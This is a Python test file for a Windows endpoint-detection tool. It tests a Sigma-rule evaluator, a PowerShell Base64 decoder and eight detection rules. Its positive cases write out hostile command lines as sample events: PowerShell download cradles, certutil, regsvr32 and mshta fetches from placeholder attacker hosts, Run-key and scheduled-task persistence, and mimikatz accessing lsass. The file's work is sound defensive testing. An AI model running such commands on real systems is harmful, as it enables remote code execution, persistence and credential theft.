"""Tests for Milestone 2: Sigma-subset evaluator, Base64 decoder, and the 8 detection rules."""

from __future__ import annotations

import base64
from pathlib import Path

from hosthunt.detect import DetectionEngine, decode_powershell_base64
from hosthunt.detect.sigma import evaluate_rule, parse_rule_dict
from hosthunt.models import NormalizedEvent

RULES_DIR = Path(__file__).resolve().parent.parent / "rules"


def _ev(
    event_id: int = 1,
    image: str | None = None,
    parent_image: str | None = None,
    command_line: str | None = None,
    target_image: str | None = None,
    granted_access: str | None = None,
    target_object: str | None = None,
    details: str | None = None,
    dest_ip: str | None = None,
) -> NormalizedEvent:
    return NormalizedEvent(
        id=1,
        timestamp="2024-05-01T10:00:00.000000Z",
        host="WS-TEST-01",
        event_id=event_id,
        image=image,
        parent_image=parent_image,
        command_line=command_line,
        target_image=target_image,
        granted_access=granted_access,
        target_object=target_object,
        details=details,
        dest_ip=dest_ip,
        user="CORP\\alice",
    )


def test_sigma_evaluator_modifiers_and_conditions() -> None:
    rule = parse_rule_dict(
        {
            "id": "test-sigma",
            "title": "Test Sigma Subset",
            "level": "medium",
            "tags": ["attack.t1059.001"],
            "detection": {
                "selection_a": {"EventID": 1, "Image|endswith": "\\cmd.exe"},
                "selection_b": {"CommandLine|contains|all": ["whoami", "/all"]},
                "selection_c": {"CommandLine|startswith": "cmd", "CommandLine|re": r"\s/c\s"},
                "filter_svc": {"User": "NT AUTHORITY\\SYSTEM"},
                "condition": "(selection_a and 1 of selection_b*) and selection_c and not filter_svc",
            },
        }
    )

    pos = _ev(event_id=1, image=r"C:\Windows\System32\cmd.exe", command_line="cmd.exe /c whoami /all")
    matched, _ = evaluate_rule(rule, pos)
    assert matched is True

    neg_filtered = _ev(event_id=1, image=r"C:\Windows\System32\cmd.exe", command_line="cmd.exe /c whoami /all")
    neg_filtered.user = "NT AUTHORITY\\SYSTEM"
    matched_f, _ = evaluate_rule(rule, neg_filtered)
    assert matched_f is False


def test_sigma_evaluator_exact_list_or_and_selection_quantifiers() -> None:
    rule = parse_rule_dict(
        {
            "id": "test-sigma-quant",
            "title": "Sigma Quantifiers & Lists",
            "level": "low",
            "detection": {
                "selection_1": {"Image|endswith": ["\\alpha.exe", "\\beta.exe"]},
                "selection_2": {"CommandLine|contains": "beacon"},
                "filter": {"User": "CORP\\svc_ok"},
                "condition": "1 of selection* and not filter",
            },
        }
    )
    assert evaluate_rule(rule, _ev(image=r"C:\Temp\beta.exe", command_line="beta.exe"))[0] is True
    assert evaluate_rule(rule, _ev(image=r"C:\Temp\other.exe", command_line="run beacon now"))[0] is True
    filtered = _ev(image=r"C:\Temp\alpha.exe", command_line="alpha.exe")
    filtered.user = "CORP\\svc_ok"
    assert evaluate_rule(rule, filtered)[0] is False
    assert evaluate_rule(rule, _ev(image=r"C:\Temp\other.exe", command_line="normal.exe"))[0] is False


def test_powershell_base64_decoding() -> None:
    script = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.10/a.ps1')"
    b64 = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
    decoded = decode_powershell_base64(f"powershell.exe -NoP -w hidden -enc {b64}")
    assert decoded == script

    utf8_b64 = base64.b64encode(b"Write-Host 'hello'").decode("ascii")
    decoded_fb = decode_powershell_base64(
        f"powershell.exe -Command [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String('{utf8_b64}'))"
    )
    assert decoded_fb == "Write-Host 'hello'"

    assert decode_powershell_base64("powershell.exe -NoProfile -Command Get-Date") is None
    assert decode_powershell_base64("powershell.exe -enc !!!notbase64!!!") is None


def test_rule_01_office_spawning_shell() -> None:
    engine = DetectionEngine.from_dirs(RULES_DIR)
    pos = _ev(
        event_id=1,
        parent_image=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
        image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line="powershell.exe -NoP",
    )
    alerts = [a for a in engine.evaluate_event(pos) if a.rule_id == "hh-0001-office-spawning-shell"]
    assert len(alerts) == 1
    assert alerts[0].technique_id == "T1204.002"
    assert alerts[0].severity == "high"

    neg = _ev(
        event_id=1,
        parent_image=r"C:\Windows\explorer.exe",
        image=r"C:\Windows\System32\cmd.exe",
        command_line="cmd.exe /c dir",
    )
    assert not [a for a in engine.evaluate_event(neg) if a.rule_id == "hh-0001-office-spawning-shell"]


def test_rule_02_encoded_obfuscated_powershell() -> None:
    engine = DetectionEngine.from_dirs(RULES_DIR)
    b64 = base64.b64encode("calc.exe".encode("utf-16-le")).decode("ascii")

    pos_enc = _ev(
        event_id=1,
        image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line=f"powershell.exe -EncodedCommand {b64}",
    )
    alerts = [a for a in engine.evaluate_event(pos_enc) if a.rule_id == "hh-0002-encoded-obfuscated-powershell"]
    assert len(alerts) == 1
    assert alerts[0].decoded_command == "calc.exe"
    assert "T1059.001" in alerts[0].technique_id
    assert "T1027" in alerts[0].technique_id

    pos_iex = _ev(
        event_id=1,
        image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line="powershell.exe -c IEX (New-Object Net.WebClient).DownloadString('http://evil.test/s.ps1')",
    )
    assert len([a for a in engine.evaluate_event(pos_iex) if a.rule_id == "hh-0002-encoded-obfuscated-powershell"]) == 1

    neg = _ev(
        event_id=1,
        image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line="powershell.exe -ExecutionPolicy Bypass -File C:\\scripts\\healthcheck.ps1",
    )
    assert not [a for a in engine.evaluate_event(neg) if a.rule_id == "hh-0002-encoded-obfuscated-powershell"]


def test_rule_03_certutil_download_decode() -> None:
    engine = DetectionEngine.from_dirs(RULES_DIR)
    pos = _ev(
        event_id=1,
        image=r"C:\Windows\System32\certutil.exe",
        command_line="certutil.exe -urlcache -split -f http://evil.example/a.exe C:\\Temp\\a.exe",
    )
    alerts = [a for a in engine.evaluate_event(pos) if a.rule_id == "hh-0003-certutil-download-decode"]
    assert len(alerts) == 1
    assert alerts[0].technique_id == "T1105"

    neg = _ev(
        event_id=1,
        image=r"C:\Windows\System32\certutil.exe",
        command_line="certutil.exe -store My",
    )
    assert not [a for a in engine.evaluate_event(neg) if a.rule_id == "hh-0003-certutil-download-decode"]


def test_rule_04_signed_binary_proxy_execution() -> None:
    engine = DetectionEngine.from_dirs(RULES_DIR)
    positives = [
        _ev(1, r"C:\Windows\System32\regsvr32.exe", command_line="regsvr32 /s /n /u /i:http://evil.test/a.sct scrobj.dll"),
        _ev(1, r"C:\Windows\System32\rundll32.exe", command_line=r"rundll32.exe C:\Users\alice\AppData\Local\Temp\evil.dll,Entry"),
        _ev(1, r"C:\Windows\System32\mshta.exe", command_line="mshta.exe https://evil.test/payload.hta"),
    ]
    for ev in positives:
        hits = [a for a in engine.evaluate_event(ev) if a.rule_id == "hh-0004-signed-binary-proxy-execution"]
        assert len(hits) == 1
        assert hits[0].technique_id == "T1218"

    neg = _ev(1, r"C:\Windows\System32\rundll32.exe", command_line=r"rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL")
    assert not [a for a in engine.evaluate_event(neg) if a.rule_id == "hh-0004-signed-binary-proxy-execution"]


def test_rule_05_registry_run_persistence() -> None:
    engine = DetectionEngine.from_dirs(RULES_DIR)
    pos = _ev(
        event_id=13,
        image=r"C:\Windows\System32\reg.exe",
        target_object=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\EvilUpdater",
        details=r"C:\Users\alice\AppData\Roaming\updater.exe",
    )
    hits = [a for a in engine.evaluate_event(pos) if a.rule_id == "hh-0005-registry-run-persistence"]
    assert len(hits) == 1
    assert hits[0].technique_id == "T1547.001"

    neg = _ev(
        event_id=13,
        image=r"C:\Windows\System32\svchost.exe",
        target_object=r"HKLM\Software\Microsoft\Windows\CurrentVersion\Explorer\ShellFolders",
        details=r"C:\Users\Public",
    )
    assert not [a for a in engine.evaluate_event(neg) if a.rule_id == "hh-0005-registry-run-persistence"]


def test_rule_06_scheduled_task_schtasks() -> None:
    engine = DetectionEngine.from_dirs(RULES_DIR)
    pos = _ev(
        event_id=1,
        image=r"C:\Windows\System32\schtasks.exe",
        command_line=r'schtasks /create /tn "SysUpdate" /tr "C:\Temp\a.exe" /sc onlogon',
    )
    hits = [a for a in engine.evaluate_event(pos) if a.rule_id == "hh-0006-scheduled-task-schtasks"]
    assert len(hits) == 1
    assert hits[0].technique_id == "T1053.005"

    neg = _ev(
        event_id=1,
        image=r"C:\Windows\System32\schtasks.exe",
        command_line="schtasks /query /fo LIST",
    )
    assert not [a for a in engine.evaluate_event(neg) if a.rule_id == "hh-0006-scheduled-task-schtasks"]


def test_rule_07_lsass_memory_access() -> None:
    engine = DetectionEngine.from_dirs(RULES_DIR)
    for mask in ("0x1010", "0x00001010", "0x1410", "0x1fffff"):
        pos = _ev(
            event_id=10,
            image=r"C:\Temp\mimikatz.exe",
            target_image=r"C:\Windows\System32\lsass.exe",
            granted_access=mask,
        )
        hits = [a for a in engine.evaluate_event(pos) if a.rule_id == "hh-0007-lsass-memory-access"]
        assert len(hits) == 1
        assert hits[0].technique_id == "T1003.001"
        assert hits[0].severity == "critical"

    neg_access = _ev(
        event_id=10,
        image=r"C:\Windows\System32\taskmgr.exe",
        target_image=r"C:\Windows\System32\lsass.exe",
        granted_access="0x1000",
    )
    assert not [a for a in engine.evaluate_event(neg_access) if a.rule_id == "hh-0007-lsass-memory-access"]

    neg_sys = _ev(
        event_id=10,
        image=r"C:\Windows\System32\csrss.exe",
        target_image=r"C:\Windows\System32\lsass.exe",
        granted_access="0x1fffff",
    )
    assert not [a for a in engine.evaluate_event(neg_sys) if a.rule_id == "hh-0007-lsass-memory-access"]


def test_rule_08_lolbin_outbound_public_ip() -> None:
    engine = DetectionEngine.from_dirs(RULES_DIR)
    pos = _ev(
        event_id=3,
        image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        dest_ip="198.51.100.44",
    )
    hits = [a for a in engine.evaluate_event(pos) if a.rule_id == "hh-0008-lolbin-outbound-public-ip"]
    assert len(hits) == 1
    assert hits[0].technique_id == "T1071.001"

    for private_ip in ("10.0.0.5", "192.168.1.50", "172.16.10.4", "127.0.0.1", "169.254.1.1"):
        neg = _ev(
            event_id=3,
            image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            dest_ip=private_ip,
        )
        assert not [a for a in engine.evaluate_event(neg) if a.rule_id == "hh-0008-lolbin-outbound-public-ip"]
